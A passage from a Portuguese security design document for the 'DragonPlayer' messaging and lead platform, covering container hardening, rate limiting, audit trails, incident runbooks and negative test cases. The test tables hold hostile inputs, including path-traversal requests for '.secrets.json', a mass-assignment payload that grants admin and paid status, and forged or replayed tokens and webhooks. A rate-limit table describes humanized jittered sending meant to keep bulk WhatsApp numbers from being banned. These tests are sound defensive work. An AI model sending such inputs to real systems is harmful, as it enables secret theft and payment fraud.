        └── session.snapshot.enc
```

#### Garantias de Isolamento Cross-Instance

1. **Zero Compartilhamento de Contexto de Navegador:** Cada instância inicializa seu próprio `launchPersistentContext` apontando estritamente para `server/data/instances/<id>/user-data`. Cookies de autenticação, `localStorage`, `sessionStorage`, `IndexedDB` e *Service Workers* de uma instância **jamais** são acessíveis por outra instância.
2. **Validação Anti-Path Traversal no `<id>` da Instância:** Antes de resolver qualquer caminho dentro de `server/data/instances/`, o backend valida o `<id>` via schema `zod` v4 (UUID estrito) e confirma com `path.resolve` que o destino final permanece estritamente contido no diretório base autorizado.
3. **Snapshots de Sessão Cifrados em Repouso:** Quando o estado de sessão (*storage state* / cookies exportados) é salvo como snapshot para backup ou recuperação rápida, o payload JSON é cifrado via `server/security/crypto.ts` (**AES-256-GCM** com IV único e `authTag`). Um acesso indevido ao arquivo de backup não permite importar cookies em outro navegador.
4. **Higienização de Artefatos Temporários:** Logs de depuração do Chromium, capturas de tela temporárias (como QR codes de pareamento) e caches transitórios são descartados com TTL curto ou mantidos apenas em memória volátil, nunca expostos em rotas estáticas públicas.

### 7.2 Gerenciamento de Ciclo de Vida e Sanitização de Processos Órfãos

Um problema clássico em sistemas com Playwright/Chromium em containers Docker é o acúmulo de processos filhos *zombie* ou órfãos após timeouts, crashes de página ou reinicializações parciais — levando a vazamento de RAM, esgotamento de PIDs e degradação severa de disponibilidade (DoS interno). O DragonPlayer mitiga esse vetor com quatro controles:

- **Init Process no Container (`init: true` / `tini`):** O container executa um processo PID 1 mínimo responsável por recolher (*reap*) processos *zombie* do Chromium e propagar sinais `SIGTERM`/`SIGINT` corretamente ao processo Node.js.
- **Shutdown Gracioso (*Graceful Teardown*):** Ao encerrar uma instância ou reiniciar o servidor, o gerenciador fecha explicitamente contextos, páginas e processos de navegador, garantindo persistência segura de snapshots cifrados e liberação de locks de arquivo em `user-data/`.
- **Varredura e Limpeza de Processos Órfãos:** Antes de relançar uma instância específica ou durante rotinas de *health check*, o orquestrador verifica locks obsoletos (`SingletonLock`) e processos remanescentes vinculados ao diretório daquela instância, encerrando-os de forma determinística.
- **Timeouts Estritos por Operação:** Navegações, seletores e ações de página possuem limites máximos de tempo, evitando que uma página externa lenta ou travada mantenha o worker bloqueado indefinidamente.

### 7.3 Hardening da Infraestrutura Docker

O empacotamento em container Docker do DragonPlayer segue as recomendações do **CIS Docker Benchmark** e das melhores práticas de segurança para workloads Node.js + Chromium:

| Controle de Hardening Docker | Implementação Arquitetural no DragonPlayer | Vetor de Ataque Mitigado |
| :--- | :--- | :--- |
| **Execução como Usuário Não-Root** | Diretiva `USER` dedicada (UID/GID não privilegiado) na imagem final; processos Node.js e Chromium nunca rodam como `root` (`UID 0`) | Escalonamento de privilégio em caso de RCE ou vulnerabilidade no Chromium/Node.js. |
| **Remoção de Linux Capabilities** | `cap_drop: ["ALL"]` no runtime do container, eliminando privilégios de kernel desnecessários (`NET_RAW`, `SYS_ADMIN`, `CHOWN`, etc.) | Movimentação lateral no host, spoofing de rede e abuso de syscalls privilegiadas. |
| **Proibição de Novos Privilégios** | `security_opt: ["no-new-privileges:true"]` impedindo binários `setuid`/`setgid` de elevar privilégios | Exploração de binários do sistema operacional base dentro do container. |
| **Exposição Mínima de Portas** | Apenas a porta interna da aplicação Express é exposta para a rede privada do Reverse Proxy (nunca `0.0.0.0` direto sem TLS na borda); zero portas de debug (`9222`/`9229`) expostas | Acesso direto sem TLS, bypass de rate limit de borda e sequestro do Chrome DevTools Protocol (CDP). |
| **Volume Persistente Protegido** | Montagem dedicada apenas em `/app/server/data` com propriedade exclusiva do usuário não-root da aplicação e permissões `0700`/`0600` | Acesso de outros containers ou usuários do host a `.secrets.json`, SQLite e `user-data/`. |
| **Limites de Recursos (Cgroups)** | Definição explícita de `mem_limit`, `cpus`, `shm_size` adequado ao Chromium e `pids_limit` | DoS no host compartilhado causado por pico de memória ou fork bomb de processos filhos. |
| **Multi-Stage Build & `.dockerignore`** | Imagem final sem ferramentas de compilação, sem `.git`, sem arquivos `.env` locais e sem `server/data/` embutido | Redução da superfície de CVEs na imagem e prevenção de vazamento de segredos em layers Docker. |
| **Isolamento de Rede Docker** | Rede bridge dedicada separando o Reverse Proxy da aplicação, sem `network_mode: host` | Sniffing ou acesso indevido a serviços paralelos no host. |

### 7.4 Topologia de Isolamento de Containers, Volumes e Instâncias

```mermaid
flowchart TB
    subgraph HOST["Host Linux Endurecido (Docker Engine)"]
        subgraph NET_PUB["Rede Externa (TLS 1.3)"]
            RP["Reverse Proxy\n(Terminação HTTPS + Headers)"]
        end

        subgraph NET_INT["Rede Bridge Interna Isolada (Sem Exposição Direta)"]
            subgraph CONT["Container DragonPlayer\nUSER non-root | cap_drop: ALL | no-new-privileges | init: tini"]
                NODE["Processo Node.js (Express API)\nPorta Interna Única"]
                MGR["Gerenciador playwright-core\nLifecycle + Orphan Reaper"]
                B1["Chromium Processo 1"]
                B2["Chromium Processo N"]
                NODE --> MGR
                MGR --> B1 & B2
            end
        end

        subgraph VOL["Volume Persistente Isolado (UID app, chmod 0700)"]
            SEC[".secrets.json (0600)"]
            DB["node:sqlite DB (0600)"]
            I1["instances/uuid-1/user-data"]
            I2["instances/uuid-N/user-data"]
        end

        RP -->|"HTTP Interno Restrito"| NODE
        NODE --> SEC & DB
        B1 --> I1
        B2 --> I2
    end
```

---

## 8. Rate Limiting, Proteção contra Abuso & Circuit Breaker Omnichannel

Plataformas de captação e disparo omnichannel enfrentam um risco duplo de disponibilidade e reputação: **na entrada**, bots e atacantes podem inundar formulários públicos, rotas de login e webhooks; **na saída**, disparos descontrolados contra Telegram, WhatsApp Business Cloud API, Evolution API ou Webhooks HTTP podem disparar bloqueios temporários (`HTTP 429 Too Many Requests`), revogação de tokens (`HTTP 401/403`) ou banimento permanente de números comerciais. O DragonPlayer resolve ambos os lados com **Rate Limiting multicamada**, **Backoff Exponencial com Jitter** e **Circuit Breaker autônomo**.

### 8.1 Rate Limiting de Entrada (Proteção de Borda e API)

A API aplica políticas diferenciadas de limitação de taxa conforme o risco e o perfil de uso de cada rota:

| Superfície / Endpoint | Chave de Contagem | Perfil de Limite | Ação ao Exceder |
| :--- | :--- | :--- | :--- |
| **Login Administrativo (`POST /api/admin/login`)** | IP + Identificador | Restritivo (poucas tentativas por janela + atraso progressivo) | `429 Too Many Requests` + registro na `HistoryTab` + alerta Telegram em surto |
| **Formulários Públicos / Funil / Checkout** | IP + Fingerprint de rota | Moderado (acomoda tráfego legítimo de anúncios, bloqueia floods) | `429 Too Many Requests` com cabeçalho `Retry-After` |
| **Webhooks de Captação (`/api/webhooks/capture/:sourceId`)** | `sourceId` + IP | Configurável por origem de tráfego | `429 Too Many Requests` preservando estabilidade do SQLite |
| **Importação em Lote (`multer` CSV)** | Sessão Admin (`sub`) | Concorrência estrita (evita múltiplas importações simultâneas de 12.000+ leads) | `429` / `409 Conflict` até conclusão do lote ativo |
| **Endpoints Autenticados (`AdminPanel` / `UserDashboard`)** | `sub` / `jti` + IP | Generoso para uso humano, bloqueia scraping/automação abusiva | `429 Too Many Requests` |

### 8.2 Controle de Taxa de Saída por Canal de Integração

Cada canal externo possui limites rígidos **por minuto (burst/throughput)** e **diários (quota acumulada)**, respeitando as políticas de qualidade dos provedores e preservando a saúde operacional da marca:

| Canal Omnichannel | Controle por Minuto | Controle Diário | Proteções Específicas do Canal |
| :--- | :--- | :--- | :--- |
| **Telegram Bot API** | Teto configurável respeitando limites globais (~30 msg/s) e por chat | Cota diária por bot/campanha | Respeito automático ao campo `retry_after` em respostas `429` da API do Telegram. |
| **WhatsApp Business Cloud API (Meta)** | Cadência controlada conforme tier de qualidade da conta WABA | Cota diária alinhada ao limite de conversas da Meta | Proteção contra degradação do *Quality Rating*; parada imediata em erros de template bloqueado ou token expirado. |
| **Evolution API / Instâncias WhatsApp** | Cadência humanizada com intervalo mínimo + jitter aleatório | Teto diário conservador por instância | Isolamento de limites por instância para evitar bloqueio em cascata de múltiplos números. |
| **Webhooks HTTP de Saída** | Limite por domínio/endpoint destino | Cota diária por integração | Timeout estrito, validação anti-SSRF pré-disparo e controle de concorrência por host destino. |

### 8.3 Backoff Exponencial com Jitter & Circuit Breaker com Pausa Automática

Quando um canal externo começa a apresentar instabilidade, latência anômala ou rejeições consecutivas, insistir no disparo em velocidade máxima agrava o problema e pode causar bloqueio definitivo da conta. O orquestrador de campanhas do DragonPlayer implementa um **Circuit Breaker determinístico por canal/campanha**:

#### Fórmula de Backoff Exponencial com Jitter

Para falhas transitórias recuperáveis (ex.: `HTTP 429`, `HTTP 502/503/504`, timeout de rede):

$$\text{delay}(n) = \min\left(\text{maxDelay},\ \text{baseDelay} \times 2^{n}\right) + \text{randomJitter}(0,\ \text{jitterMax})$$

O acréscimo de *jitter* aleatório evita o efeito *thundering herd* (múltiplas campanhas tentando reconectar exatamente no mesmo milissegundo após uma oscilação de rede).

#### Classificação de Falhas e Pausa Automática de Campanhas

1. **Falhas Transitórias (Retry com Backoff):** Timeouts de rede, erros `5xx` e `429 Too Many Requests` incrementam o contador de falhas consecutivas e aplicam espera exponencial.
2. **Falhas Críticas de Credencial / Bloqueio (`401 Unauthorized`, `403 Forbidden`, conta suspensa):** **Abrem o circuito imediatamente** (sem gastar retries inúteis), pausam automaticamente a campanha afetada, registram o motivo detalhado na `HistoryTab` e disparam alerta imediato via Telegram para intervenção humana.
3. **Limiar de Falhas Consecutivas (*Failure Threshold*):** Ao atingir `N` falhas consecutivas no mesmo canal, o Circuit Breaker transiciona para o estado `OPEN`, suspendendo automaticamente a campanha e preservando o ponteiro exato de progresso para retomada segura sem duplicar mensagens já entregues.

### 8.4 Máquina de Estados do Circuit Breaker Omnichannel

```mermaid
stateDiagram-v2
    [*] --> CLOSED: Campanha Iniciada / Canal Saudável

    CLOSED --> CLOSED: Envio OK (zera contador de falhas consecutivas)
    CLOSED --> CLOSED: Falha transitória < Limiar (aplica Backoff Exponencial + Jitter)
    CLOSED --> OPEN: Falhas consecutivas >= Limiar OU Erro Crítico (401/403/Ban)

    state OPEN {
        [*] --> Paused: Pausa automática da campanha
        Paused --> Alerted: Registra na HistoryTab + Envia Alerta Telegram
        Alerted --> Cooldown: Aguarda janela de resfriamento ou ação do Admin
    }

    OPEN --> HALF_OPEN: Fim do cooldown ou teste controlado de retomada
    HALF_OPEN --> CLOSED: Disparo sonda (probe) bem-sucedido (retoma campanha)
    HALF_OPEN --> OPEN: Disparo sonda falhou (reabre circuito e mantém pausa)
```

---

## 9. Auditoria Forense, Observabilidade de Segurança & Playbook de Resposta a Incidentes

Controles preventivos (criptografia, autenticação, validação e isolamento) reduzem drasticamente a probabilidade de comprometimento, mas uma arquitetura de segurança madura assume o princípio de **Assume Breach**: é indispensável detectar anomalias rapidamente, preservar evidências forenses confiáveis e executar procedimentos padronizados de contenção e recuperação. No DragonPlayer, essa capacidade é sustentada pela **trilha de auditoria persistente (`HistoryTab`)**, pelos **alertas críticos em tempo real via Telegram** e por um **Playbook de Resposta a Incidentes alinhado ao NIST SP 800-61**.

### 9.1 Arquitetura da Trilha de Auditoria Forense (`HistoryTab`)

A `HistoryTab` do `AdminPanel` não é um mero log de conveniência operacional: ela consolida a trilha de auditoria de eventos administrativos, transacionais, de conformidade LGPD e de segurança persistida no `node:sqlite`.

#### Estrutura Canônica de um Registro de Auditoria

Todo evento relevante registrado na camada de auditoria segue um contrato estruturado e determinístico:

| Campo do Evento | Tipo | Descrição e Finalidade Forense | Política de Sanitização |
| :--- | :--- | :--- | :--- |
| `event_id` | UUID v4 | Identificador único para correlação entre `HistoryTab`, logs de container e alertas Telegram | Seguro para exibição |
| `timestamp_utc` | ISO-8601 UTC | Carimbo de tempo padronizado em UTC (evita ambiguidade de fuso horário em investigações) | Seguro para exibição |
| `category` | Enum | Domínio do evento (`AUTH`, `CRYPTO`, `WEBHOOK`, `CAMPAIGN`, `LGPD`, `PLAYWRIGHT`, `IMPORT_EXPORT`) | Seguro para exibição |
| `action` | String | Ação específica executada (ex.: `ADMIN_LOGIN_FAILED`, `NIXPAY_SIGNATURE_INVALID`, `OPT_OUT_APPLIED`) | Seguro para exibição |
| `severity` | Enum | Nível operacional (`INFO`, `WARN`, `HIGH`, `CRITICAL`) | Seguro para exibição |
| `actor_id` | String | Identificador do operador (`sub`/`jti`), `sourceId` de webhook ou `SYSTEM` | Nunca inclui senha ou token |
| `origin_ip` | String | Endereço IP de origem extraído de forma segura do Reverse Proxy confiável (`trust proxy` restrito) | Retenção controlada |
| `resource_ref` | String | ID do recurso afetado (campanha, integração, instância Playwright ou hash/ID do lead) | Minimização de PII |
| `outcome` | Enum | Resultado da operação (`SUCCESS`, `DENIED`, `FAILED`, `BLOCKED`, `IDEMPOTENT_SKIP`) | Seguro para exibição |
| `metadata_json` | JSON Sanitizado | Contexto técnico mínimo (código HTTP, contador de falhas, motivo do Circuit Breaker) | **Redação obrigatória** de segredos |

#### Taxonomia de Eventos Auditados por Domínio

| Código de Evento | Categoria | Severidade | Gatilho no DragonPlayer | Dispara Alerta Telegram? |
| :--- | :--- | :---: | :--- | :---: |
| `AUTH_LOGIN_SUCCESS` | `AUTH` | `INFO` | Autenticação administrativa bem-sucedida (`AdminPanel`) | Opcional (configurável) |
| `AUTH_LOGIN_FAILED` | `AUTH` | `WARN` | Falha de credencial no login administrativo | Sim, acima do limiar de brute-force |
| `AUTH_TOKEN_REVOKED` | `AUTH` | `INFO` | Logout explícito ou revogação administrativa de `jti` | Não |
| `AUTH_ACCESS_DENIED` | `AUTH` | `WARN` | Tentativa de acesso sem escopo válido em rota protegida | Sim, em padrão repetitivo |
| `CRYPTO_INTEGRITY_ERROR` | `CRYPTO` | `CRITICAL` | Falha de verificação `authTag` AES-256-GCM em credencial ou snapshot | **Sim (Imediato)** |
| `SECRET_UPDATED` | `CRYPTO` | `HIGH` | Criação ou rotação de credencial de integração (NixPay/Meta/Telegram) | **Sim (Imediato)** |
| `WH_NIXPAY_SIG_INVALID` | `WEBHOOK` | `CRITICAL` | Assinatura HMAC inválida ou timestamp expirado no webhook NixPay | **Sim (Imediato)** |
| `WH_NIXPAY_RECONCILED` | `WEBHOOK` | `INFO` | Pagamento confirmado e acesso liberado com idempotência | Opcional (notificação operacional) |
| `WH_CAPTURE_AUTH_FAIL` | `WEBHOOK` | `WARN` | Requisição não autorizada em `/api/webhooks/capture/:sourceId` | Sim, em surto |
| `SSRF_TARGET_BLOCKED` | `WEBHOOK` | `HIGH` | Tentativa de configurar ou disparar Webhook HTTP para IP privado/metadata | **Sim (Imediato)** |
| `CB_CAMPAIGN_PAUSED` | `CAMPAIGN` | `HIGH` | Circuit Breaker aberto por falhas consecutivas ou erro `401`/`403` no canal | **Sim (Imediato)** |
| `LGPD_OPT_OUT_APPLIED` | `LGPD` | `INFO` | Titular adicionado à Lista de Supressão (descadastramento imediato) | Não |
| `LGPD_DISPATCH_SUPPRESSED` | `LGPD` | `INFO` | Disparo bloqueado atomicamente pela verificação pré-envio de Opt-out | Não |
| `IMPORT_BATCH_COMPLETED` | `IMPORT_EXPORT` | `INFO` | Lote de leads (ex.: 12.000+) processado com contagem de válidos/rejeitados | Não |
| `EXPORT_CSV_GENERATED` | `IMPORT_EXPORT` | `HIGH` | Exportação de base de leads em CSV sanitizado realizada por operador | **Sim (Auditoria de Exfiltração)** |
| `PW_ORPHAN_REAPED` | `PLAYWRIGHT` | `WARN` | Processo órfão do Chromium detectado e encerrado pelo gerenciador | Sim, se recorrente |

#### Política de Higienização Absoluta de Logs e Alertas

Uma regra inegociável da camada de observabilidade do DragonPlayer é **Zero Secrets in Logs**:
- Um sanitizador central de metadados intercepta qualquer objeto antes da gravação no `node:sqlite`, `stdout` ou envio ao Telegram, substituindo automaticamente valores associados a chaves sensíveis (`token`, `secret`, `password`, `authorization`, `apiKey`, `cookie`, `authTag`, `privateKey`) por `[REDACTED]`.
- Stack traces detalhados são restringidos a logs internos estruturados e **jamais** retornados ao cliente HTTP em ambiente de produção.

### 9.2 Sistema de Alertas Críticos em Tempo Real via Telegram

Para garantir detecção em segundos mesmo fora do horário comercial — sem exigir que um operador monitore a `HistoryTab` continuamente — eventos de severidade `HIGH` e `CRITICAL` são encaminhados de forma assíncrona a um canal administrativo restrito via **Telegram Bot API**:

- **Deduplicação e Janela de Agregação (Anti-Alert Fatigue):** Se um atacante disparar 500 requisições inválidas contra o webhook NixPay em 10 segundos, o sistema agrupa os eventos por assinatura de alerta e envia um resumo consolidado com contagem e janela temporal, evitando que o próprio canal de alertas sofra rate limit (`429`) do Telegram.
- **Formato Sanitizado do Alerta:** O alerta contém exclusivamente `[SEVERIDADE]`, `event_id`, `action`, `timestamp_utc`, `resource_ref` e recomendação inicial de triagem — **nunca** inclui payloads brutos de leads, tokens, senhas ou chaves NixPay.
- **Falha Isolada (Non-Blocking):** Uma indisponibilidade momentânea da API do Telegram jamais bloqueia a transação principal nem suprime o registro persistente na `HistoryTab`.

### 9.3 Matriz de Classificação de Severidade (SEV-1 a SEV-4)

| Severidade | Critério de Classificação | Exemplos no DragonPlayer | SLA de Triagem | SLA de Contenção |
| :---: | :--- | :--- | :---: | :---: |
| **SEV-1 (Crítico)** | Comprometimento confirmado de credenciais, fraude ativa em checkout, vazamento de PII ou execução arbitrária | Vazamento de chave NixPay/Meta, falha de integridade em `.secrets.json`, acesso não autorizado ao `AdminPanel`, incidente LGPD com exposição de leads | **<= 15 min** | **<= 1 hora** |
| **SEV-2 (Alto)** | Ataque ativo contido parcialmente, indisponibilidade de canal crítico ou tentativa persistente de exploração | Surto de assinaturas inválidas no webhook NixPay, Circuit Breaker aberto por `401/403` em canal principal, tentativa de SSRF bloqueada | **<= 30 min** | **<= 4 horas** |
| **SEV-3 (Médio)** | Anomalia operacional ou abuso automatizado absorvido pelas defesas de borda | Flood em Landing Page/webhook contido por Rate Limit, processos órfãos recorrentes no Playwright, falhas pontuais de upload `multer` | **<= 4 horas** | **<= 24 horas** |
| **SEV-4 (Baixo)** | Evento informativo ou desvio menor sem impacto em confidencialidade, integridade ou disponibilidade | Erro isolado de validação `zod` v4, retry idempotente legítimo do NixPay, opt-out padrão | **<= 24 horas** | Próximo ciclo |

### 9.4 Ciclo de Resposta a Incidentes (NIST SP 800-61)

```mermaid
flowchart LR
    P1["1. Preparação\n(.secrets 0600, Backups,\nAlertas Telegram, Runbooks)"] --> P2["2. Detecção & Triagem\n(HistoryTab + Alerta TG\nClassificação SEV-1..4)"]
    P2 --> P3["3. Contenção Imediata\n(Revogação jti, Pausa Campanha,\nRotação Token, Bloqueio IP)"]
    P3 --> P4["4. Erradicação\n(Patch, Limpeza de Instância,\nInvalidação de Sessões)"]
    P4 --> P5["5. Recuperação\n(Restore Validado, Smoke Test,\nMonitoramento Intensivo)"]
    P5 --> P6["6. Post-Mortem\n(Causa Raiz, Teste Negativo\nNovo, Atualização Playbook)"]
    P6 -.->|"Melhoria Contínua"| P1
```

### 9.5 Runbooks Operacionais Específicos do DragonPlayer

#### Runbook A — Suspeita de Vazamento de Credencial de Integração (Telegram / WhatsApp / Evolution / NixPay)
1. **Contenção Imediata (0–15 min):**
   - Pausar todas as campanhas vinculadas ao canal afetado no `AdminPanel`.
   - Revogar imediatamente a credencial comprometida diretamente no painel do provedor externo (BotFather no Telegram, Meta Business Manager para WhatsApp Cloud API, painel Evolution API ou painel NixPay).
2. **Investigação Forense (15–60 min):**
   - Consultar a `HistoryTab` filtrando por `SECRET_UPDATED`, `CRYPTO_INTEGRITY_ERROR` e envios recentes do canal para identificar a janela exata de exposição e se houve disparos não autorizados.
   - Auditar acessos ao host Docker e permissões de `server/data/.secrets.json` (`stat` deve permanecer `0600`).
3. **Erradicação e Rotação:**
   - Emitir nova credencial no provedor externo e cadastrá-la no DragonPlayer (cifrada automaticamente em AES-256-GCM com novo IV único).
   - Caso haja suspeita de acesso ao volume `server/data/`, executar **rotação completa da chave mestra** e re-cifragem de todos os segredos e snapshots de sessão.
4. **Recuperação:**
   - Validar disparo sonda (*probe*) em destinatário interno de teste antes de retomar campanhas pausadas.

#### Runbook B — Ataque de Forja ou Flood em Webhooks (NixPay ou Captação `/api/webhooks/capture/:sourceId`)
1. **Detecção:** Alerta Telegram `WH_NIXPAY_SIG_INVALID` ou pico de `401`/`429` em `/api/webhooks/capture/:sourceId`.
2. **Verificação de Integridade Financeira:**
   - Confirmar no `node:sqlite` que nenhuma transação foi promovida a `paid` sem correspondente válido no painel oficial da **NixPay** (reconciliação cruzada).
   - Confirmar que todas as tentativas forjadas foram barradas antes da transação de banco.
3. **Contenção na Borda:**
   - Bloquear faixas de IP/ASN ofensores no Reverse Proxy/WAF de borda.
   - Para `/api/webhooks/capture/:sourceId` comprometido, rotacionar imediatamente o segredo daquela origem específica sem impactar as demais fontes legítimas.
4. **Higienização:** Caso alguma fonte legítima tenha tido sua chave vazada e injetado leads falsos, isolar e expurgar os registros por `sourceId` + janela temporal usando a trilha de auditoria.

#### Runbook C — Suspeita de Comprometimento ou Falha de Integridade em Instância `playwright-core`
1. **Contenção:**
   - Encerrar imediatamente a instância afetada no gerenciador Playwright e confirmar ausência de processos Chromium remanescentes vinculados ao seu UUID.
   - Revogar a sessão ativa diretamente no serviço web pareado (desconectar dispositivo/sessão).
2. **Preservação e Análise:**
   - Caso o gatilho tenha sido `CRYPTO_INTEGRITY_ERROR` ao carregar `session.snapshot.enc`, preservar cópia forense do arquivo corrompido fora do volume ativo antes da limpeza.
   - Inspecionar permissões do diretório `server/data/instances/<id>/user-data` e logs do container para descartar acesso cruzado ou corrupção de disco.
3. **Erradicação e Reconstrução Limpa:**
   - Remover integralmente o diretório `user-data` e o snapshot comprometido, criar nova instância com novo UUID v4 e realizar novo pareamento limpo sob monitoramento.

#### Runbook D — Incidente de Privacidade ou Reclamação de Contato Pós-Opt-out (LGPD)
1. **Ação Imediata (<= 30 min):**
   - Verificar o identificador normalizado do titular na Lista de Supressão e assegurar que o status `OPT_OUT` esteja ativo globalmente em todos os canais.
2. **Auditoria de Evidências na `HistoryTab`:**
   - Extrair a linha do tempo completa do titular: data/hora e origem do **Opt-in**, data/hora da solicitação de **Opt-out** e data/hora de cada tentativa de disparo (`SENT` vs. `SUPPRESSED_OPT_OUT`).
3. **Análise de Causa Raiz:**
   - Investigar se houve falha de normalização (ex.: telefone cadastrado com e sem o nono dígito ou DDI `+55` divergente) e corrigir o normalizador E.164 com teste de regressão obrigatório.
4. **Comunicação e Conformidade (Art. 48 LGPD):**
   - Em caso de incidente confirmado com risco ou dano relevante aos titulares, acionar imediatamente o encarregado de dados (DPO) da empresa contratante para avaliação de comunicação à **ANPD** e aos titulares afetados dentro do prazo legal.

#### Runbook E — Suspeita de Comprometimento de Sessão Administrativa (`AdminPanel`)
1. **Contenção Imediata:**
   - Revogar todos os `jti` ativos e **rotacionar o segredo de assinatura HMAC-SHA-256** em `server/data/.secrets.json`, invalidando instantaneamente 100% dos tokens administrativos em circulação.
   - Alterar imediatamente as credenciais de login administrativo.
2. **Revisão de Ações Privilegiadas:**
   - Auditar na `HistoryTab` todas as ações executadas na janela suspeita, com atenção especial a `EXPORT_CSV_GENERATED`, `SECRET_UPDATED`, criação de Webhooks HTTP de saída e campanhas disparadas.
3. **Hardening Adicional:**
   - Restringir temporariamente o acesso às rotas `/api/admin/*` por allowlist de IP/VPN no Reverse Proxy até a conclusão da análise forense.

---

## 10. Matriz Completa de Testes Negativos de Segurança (*Abuse Cases*)

Segurança que não é testada continuamente degrada silenciosamente a cada refatoração. Além dos testes funcionais de funil, checkout e campanhas, o DragonPlayer adota uma abordagem orientada a **Casos de Abuso (*Abuse-Case Driven Security Testing*)**: cada controle defensivo crítico descrito nas seções anteriores possui cenários negativos explícitos que comprovam que o sistema **falha de forma fechada (*fail-closed*)** diante de entradas hostis, tokens forjados, payloads adulterados e tentativas de contorno.

### 10.1 Testes Negativos — Criptografia & Gestão de Segredos (`crypto.ts`, `e2ee.ts`, `secureStorage.ts`)

| ID | Cenário de Abuso (Vetor Testado) | Entrada / Condição Hostil | Comportamento Esperado (*Fail-Closed*) |
| :--- | :--- | :--- | :--- |
| **NEG-CRY-01** | **Adulteração de 1 bit no Ciphertext (AES-256-GCM)** | Alterar um único caractere no segmento `<ciphertext>` de uma credencial salva no SQLite e tentar decifrar | `crypto.ts` rejeita via verificação de `authTag`, lança erro de integridade sem retornar texto claro e registra `CRYPTO_INTEGRITY_ERROR`. |
| **NEG-CRY-02** | **Adulteração da `authTag` ou Truncamento** | Substituir ou truncar a `authTag` de 16 bytes por 8 bytes ou zeros | Decifragem falha imediatamente; zero bytes parciais retornados. |
| **NEG-CRY-03** | **Reutilização de IV (Unicidade de Nonce)** | Cifrar exatamente o mesmo token de bot duas vezes consecutivas (`encrypt(x)` vs `encrypt(x)`) | Os dois envelopes gerados devem possuir IVs distintos de 12 bytes e ciphertexts completamente diferentes. |
| **NEG-CRY-04** | **Decifragem com Envelope Malformado / Versão Inválida** | Passar string sem delimitadores, versão desconhecida (`v99:...`) ou Base64 corrompido | Rejeição imediata com exceção tipada sem vazamento de stack trace na API. |
| **NEG-CRY-05** | **Vazamento de Segredo em Resposta GET do `AdminPanel`** | Consultar `GET /api/admin/integrations` após salvar token Telegram, WhatsApp e chave NixPay | Resposta retorna apenas metadados e sufixo mascarado; texto claro nunca trafega de volta ao browser. |
| **NEG-CRY-06** | **Adulteração de `secureStorage.ts` no DevTools** | Modificar manualmente o valor armazenado em `localStorage`/`sessionStorage` via console do navegador | `secureStorage.ts` detecta corrupção/falha de integridade, descarta o item e exige nova autenticação limpa. |
| **NEG-CRY-07** | **Acesso Público Direto a `.secrets.json` ou SQLite** | Requisitar `GET /server/data/.secrets.json`, `GET /.secrets.json` ou `GET /../server/data/.secrets.json` | Servidor responde `404`/`403`; diretório `server/data/` não é montado em rotas estáticas. |

### 10.2 Testes Negativos — Autenticação, Autorização & Isolamento (`authMiddleware.ts`)

| ID | Cenário de Abuso (Vetor Testado) | Entrada / Condição Hostil | Comportamento Esperado (*Fail-Closed*) |
| :--- | :--- | :--- | :--- |
| **NEG-AUTH-01** | **Token Administrativo com Assinatura Alterada** | Alterar payload (ex.: estender `exp`) mantendo assinatura HMAC original | `authMiddleware.ts` rejeita com `401 Unauthorized` usando `crypto.timingSafeEqual`. |
| **NEG-AUTH-02** | **Token Administrativo Expirado (`exp` no passado)** | Enviar token com assinatura criptograficamente válida porém `exp < now` | Rejeição imediata com `401 Unauthorized`; acesso negado a todas as rotas `/api/admin/*`. |
| **NEG-AUTH-03** | **Reuso de Token após Logout / Revogação (`jti`)** | Realizar logout e reenviar o mesmo token válido ainda dentro do TTL original | Rejeição imediata com `401 Unauthorized` pela lista de revogação de `jti`. |
| **NEG-AUTH-04** | **Escalonamento de Privilégio (`UserDashboard` -> `AdminPanel`)** | Usar credencial/sessão válida de cliente final para chamar `POST /api/admin/campaigns` ou `GET /api/admin/leads` | Bloqueio estrito com `403 Forbidden`; evento `AUTH_ACCESS_DENIED` auditado na `HistoryTab`. |
| **NEG-AUTH-05** | **BOLA / IDOR na `UserDashboard`** | Cliente A autenticado requisita `/api/user/orders/<id_do_cliente_B>` | API retorna `403 Forbidden` ou `404 Not Found` sem vazar existência ou dados do pedido do Cliente B. |
| **NEG-AUTH-06** | **Mass Assignment em Cadastro/Checkout** | Enviar `{"name": "Lead", "role": "admin", "status": "paid", "opt_in": true}` em endpoint público | `zod` v4 descarta/rejeita campos não permitidos (`role`, `status`); registro nunca nasce com privilégio ou status pago. |
| **NEG-AUTH-07** | **Brute-Force no Login Administrativo** | Disparar 20+ tentativas consecutivas de senha incorreta em `POST /api/admin/login` | Rate limiter bloqueia com `429 Too Many Requests` + `Retry-After` e dispara alerta Telegram de surto. |
| **NEG-AUTH-08** | **Header `Authorization` Malformado ou Ausente** | Enviar `Bearer `, `Basic ...`, múltiplos headers ou token truncado | Falha fechada (`401 Unauthorized`) sem lançar exceção não tratada (`500`). |

### 10.3 Testes Negativos — Webhooks NixPay & Captação (`/api/webhooks/capture/:sourceId`)

| ID | Cenário de Abuso (Vetor Testado) | Entrada / Condição Hostil | Comportamento Esperado (*Fail-Closed*) |
| :--- | :--- | :--- | :--- |
| **NEG-WH-01** | **Webhook NixPay sem Assinatura ou com Assinatura Inválida** | Enviar payload `status: "paid"` sem header HMAC ou com assinatura incorreta | Rejeição `401 Unauthorized`, pedido permanece `pending`, alerta `WH_NIXPAY_SIG_INVALID` no Telegram. |
| **NEG-WH-02** | **Replay Attack no Webhook NixPay** | Capturar webhook legítimo assinado e reenviá-lo 10 minutos depois (fora da janela anti-replay) | Rejeição `401 Unauthorized` por expiração do timestamp; zero reprocessamento. |
| **NEG-WH-03** | **Retry Duplicado / Race Condition no Webhook NixPay** | Disparar 5 requisições simultâneas idênticas com o mesmo `eventId` assinado | Exatamente 1 transação SQLite efetiva a liberação; as 4 restantes retornam `200 OK` idempotente sem duplicar acesso ou disparos. |
| **NEG-WH-04** | **Regressão de Estado de Pagamento** | Enviar evento atrasado `pending` após pedido já confirmado como `paid` ou `refunded` | Máquina de estados ignora regressão inválida e preserva o estado autoritativo no SQLite. |
| **NEG-WH-05** | **Webhook de Captação com `sourceId` Cruzado** | Usar token válido da origem `source-A` para postar em `/api/webhooks/capture/source-B` | Rejeição `401`/`403`; credencial vinculada estritamente ao seu `sourceId`. |
| **NEG-WH-06** | **Payload Inflation em Webhook de Captação** | Enviar JSON de 5 MB ou com 10.000 chaves extras em `/api/webhooks/capture/:sourceId` | Limite de corpo Express (`413 Payload Too Large`) ou rejeição `zod` v4 antes da camada de serviço. |

### 10.4 Testes Negativos — Injeção (SQLi, XSS, CSV Formula Injection & Path Traversal)

